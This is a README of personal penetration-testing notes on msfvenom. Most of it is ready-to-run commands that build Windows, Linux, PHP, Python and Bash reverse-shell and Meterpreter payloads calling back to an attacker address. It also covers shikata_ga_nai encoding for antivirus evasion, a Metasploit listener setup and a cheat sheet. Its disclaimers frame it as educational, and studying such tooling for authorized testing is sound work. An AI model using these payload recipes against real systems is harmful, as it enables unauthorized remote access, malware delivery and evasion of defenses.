# 💣 Payload Concepts & Msfvenom Payload Generation (Windows & Linux)

This repository contains my personal notes on payload concepts and payload generation
using `msfvenom`, focused on ethical hacking and penetration testing.

> ⚠️ **For educational and authorized testing purposes only.**
> Never use these techniques on systems you do not have explicit permission to test.

---

## 📌 What is a Payload?

A payload is the part of an exploit that performs the actual action on a target system
after successful exploitation.

Common actions include:
- Reverse shell access
- Command execution
- Meterpreter sessions
- Post-exploitation control

---

## 🧩 Payload Types

### Reverse Payload
- Target connects **back** to the attacker
- Works well behind NAT and firewalls (most common in real engagements)

| Payload | Description |
|---------|-------------|
| `reverse_tcp` | Raw TCP reverse shell |
| `reverse_http` | HTTP-based reverse shell (blends with web traffic) |
| `reverse_https` | Encrypted HTTPS reverse shell (harder to detect) |

### Bind Payload
- Target opens a **listening port**
- Attacker connects directly to target

| Payload | Description |
|---------|-------------|
| `bind_tcp` | Opens TCP port on target |

> ⚠️ Bind payloads are less reliable due to inbound firewall restrictions on targets.

---

## 🔵 Staged vs Stageless Payloads

This is one of the most important distinctions in msfvenom.

| Type | Separator | Example | How it Works |
|------|-----------|---------|--------------|
| **Staged** | `/` | `windows/meterpreter/reverse_tcp` | Small stager sent first → fetches full payload from attacker |
| **Stageless** | `_` | `windows/meterpreter_reverse_tcp` | Full payload embedded in one file |

**When to use which:**

| Staged | Stageless |
|--------|-----------|
| Smaller file size | Larger file size |
| Requires active Metasploit listener | Can be caught by Netcat too |
| Better for size-restricted exploits | Better for offline / standalone use |
| Needs network connection to pull stage | Self-contained |

---

## 🔐 Meterpreter vs Shell Payload

### Shell Payload
- Basic command execution only
- Limited post-exploitation capability
- Lightweight — good for quick access

### Meterpreter Payload
- Fully interactive session
- **Runs entirely in memory** (fileless — harder to detect by AV)
- Supports post-exploitation modules (`hashdump`, `migrate`, `getsystem`, etc.)
- Encrypted communication channel
- More powerful and stealthy

---

## 🚀 What is Msfvenom?

`msfvenom` is a standalone payload generator and encoder from the **Metasploit Framework**.

It replaced two older tools:
- `msfpayload` (payload generation)
- `msfencode` (encoding)

Main purposes:
- Generate reverse shell / Meterpreter payloads
- Encode payloads to evade basic AV detection
- Export payloads in multiple formats (exe, elf, apk, php, py, etc.)

---

## 🔹 Basic Syntax

```bash
msfvenom -p <payload> LHOST=<attacker_ip> LPORT=<port> -f <format> -o <output_file>
```

---

## 🔹 Common Options

| Option | Description |
|--------|-------------|
| `-p` | Payload name |
| `LHOST` | Attacker IP address (your machine) |
| `LPORT` | Listening port on attacker |
| `-f` | Output format (exe, elf, php, py, raw, etc.) |
| `-o` | Output file name |
| `-e` | Encoder (e.g., `x86/shikata_ga_nai`) |
| `-i` | Number of encoding iterations |
| `-b` | Bad characters to avoid (e.g., `"\x00\x0a"`) |
| `-a` | Architecture (x86 / x64) |
| `--platform` | Target platform (windows, linux, etc.) |
| `-l payloads` | List all available payloads |

---

## 🔍 List Available Payloads

```bash
# List all payloads
msfvenom -l payloads

# Filter by keyword
msfvenom -l payloads | grep "windows/x64/meterpreter"
msfvenom -l payloads | grep "linux/x86"
```

---

## 🪟 Windows Payload Generation

### Windows x86 Meterpreter Reverse TCP (Staged)
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe -o shell.exe
```

### Windows x64 Meterpreter Reverse TCP (Staged) ✅ Recommended
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe -o shell64.exe
```
> Use `x64` for modern 64-bit Windows targets (Windows 10/11, Server 2016+).

### Windows CMD Reverse Shell (Staged)
```bash
msfvenom -p windows/shell/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe -o cmd_shell.exe
```

### Windows Meterpreter Reverse HTTPS (Encrypted — Stealthier)
```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.1.10 LPORT=443 -f exe -o https_shell.exe
```

---

## 🐧 Linux Payload Generation

### Linux x86 Meterpreter Reverse TCP (Staged)
```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f elf -o shell.elf
```

### Linux x64 Meterpreter Reverse TCP (Staged) ✅ Recommended
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f elf -o shell64.elf
```

### Linux Basic Reverse Shell (Stageless)
```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f elf -o rev.elf
```

> After transferring ELF files to target, always make them executable:
> ```bash
> chmod +x shell.elf && ./shell.elf
> ```

---

## 🌐 Web / Script Payloads

### PHP Reverse Shell (Web Application Testing)
```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f raw -o shell.php
```

### Python Reverse Shell
```bash
msfvenom -p cmd/unix/reverse_python LHOST=192.168.1.10 LPORT=4444 -f raw -o shell.py
```

### Bash Reverse Shell
```bash
msfvenom -p cmd/unix/reverse_bash LHOST=192.168.1.10 LPORT=4444 -f raw -o shell.sh
```

---

## 🔒 Encoding Payloads (Basic AV Evasion)

Encoding changes the payload's byte signature to bypass simple AV detection.

```bash
# Single encoding pass
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 \
  -e x86/shikata_ga_nai -f exe -o encoded_shell.exe

# Multiple encoding iterations (more obfuscation)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -f exe -o encoded_shell.exe
```

> ⚠️ Note: `shikata_ga_nai` is x86-only. For x64 payloads, encoding options are more limited.
> Modern AV/EDR solutions often detect encoded payloads. Encoding alone is not enough for real engagements.

### List All Encoders
```bash
msfvenom -l encoders
```

---

## 🚫 Bad Characters

Some exploits have restricted bytes (e.g., null byte `\x00` breaks string operations).
Use `-b` to exclude them:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 \
  -b "\x00\x0a\x0d" -f exe -o shell_nobadchars.exe
```

---

## 📡 Setting Up the Listener (Metasploit)

After generating the payload, set up a handler to catch the connection:

```bash
msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp   # must match payload used
set LHOST 192.168.1.10
set LPORT 4444
run
```

> ⚠️ The `payload` in the handler **must exactly match** the payload used in msfvenom.

---

## 📋 Output Format Reference

| Format | Platform | Extension |
|--------|----------|-----------|
| `exe` | Windows | `.exe` |
| `elf` | Linux | `.elf` |
| `macho` | macOS | — |
| `apk` | Android | `.apk` |
| `php` | Web (PHP) | `.php` |
| `py` | Python | `.py` |
| `sh` | Bash/Unix | `.sh` |
| `raw` | Raw shellcode | — |
| `c` | C source code | `.c` |

---

## 📝 Quick Reference Cheat Sheet

```bash
# Windows x64 Meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe -o win.exe

# Linux x64 Meterpreter
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf -o lin.elf

# PHP Web Shell
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw -o shell.php

# Encoded Windows Payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -e x86/shikata_ga_nai -i 5 -f exe -o encoded.exe

# Multi Handler Listener
msf> use exploit/multi/handler
msf> set payload <same_as_msfvenom>
msf> set LHOST <IP>
msf> set LPORT <PORT>
msf> run
```

---

## ⚠️ Legal Disclaimer

These techniques are documented for **educational purposes** and **authorized penetration testing only**.
Unauthorized use against systems you do not own or have explicit written permission to test is **illegal**
and violates laws such as the Computer Fraud and Abuse Act (CFAA) and similar laws worldwide.

**Always obtain written authorization before testing any system.**


## License
This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.
